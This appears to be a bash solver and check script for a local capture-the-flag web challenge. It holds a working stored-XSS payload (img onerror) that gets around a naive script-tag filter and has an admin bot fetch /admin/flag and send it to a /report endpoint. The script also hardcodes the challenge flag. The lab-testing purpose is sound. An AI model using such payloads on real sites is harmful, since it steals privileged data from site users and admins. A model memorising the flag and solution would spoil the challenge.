#!/usr/bin/env bash
set -e
cd "$(dirname "$0")"
PORT=8013
FLAG="OWL{st0r3d_xss_b0t_pwn3d_3ch0_ch4mb3r_13c9d1}"
BASE="http://127.0.0.1:$PORT"
echo "=== challenge-13-echo-chamber ==="
docker compose up -d --build
for i in $(seq 1 40); do curl -sf $BASE/ >/dev/null && break || sleep 1; done
echo "[+] up"
if curl -sf $BASE/ | grep -q "$FLAG"; then echo "FAIL leaked on homepage"; exit 1; fi
# filter check: <script> must be neutralized
curl -s -d "user=t&msg=<script>alert(1)</script>" $BASE/post -o /dev/null
if curl -sf $BASE/ | grep -q "<script>alert(1)</script>"; then echo "FAIL script tag not filtered"; exit 1; fi
echo "[+] naive filter active"
# admin console must be forbidden directly
if curl -sf $BASE/admin/flag 2>/dev/null | grep -q "$FLAG"; then echo "FAIL admin flag directly readable"; exit 1; fi
echo "[+] /admin/flag forbidden for player"
# stored XSS with exfil to /report
PAYLOAD='<img src=x onerror="fetch('"'"'/admin/flag'"'"').then(r=>r.text()).then(t=>fetch('"'"'/report?flag='"'"'+encodeURIComponent(t)))">'
curl -s -d "user=pwn&msg=$PAYLOAD" $BASE/post -o /dev/null
curl -sf $BASE/ | grep -q "onerror" || { echo "FAIL payload not stored"; exit 1; }
echo "[+] payload stored, waiting for bot..."
FOUND=""
for i in $(seq 1 15); do
  sleep 2
  if curl -sf $BASE/report | grep -q "$FLAG"; then FOUND=1; break; fi
done
[ -n "$FOUND" ] || { echo "FAIL flag not exfiltrated to /report"; docker compose logs bot | tail -5; exit 1; }
echo "[PASS] stored XSS → bot → /report → flag"
docker compose down
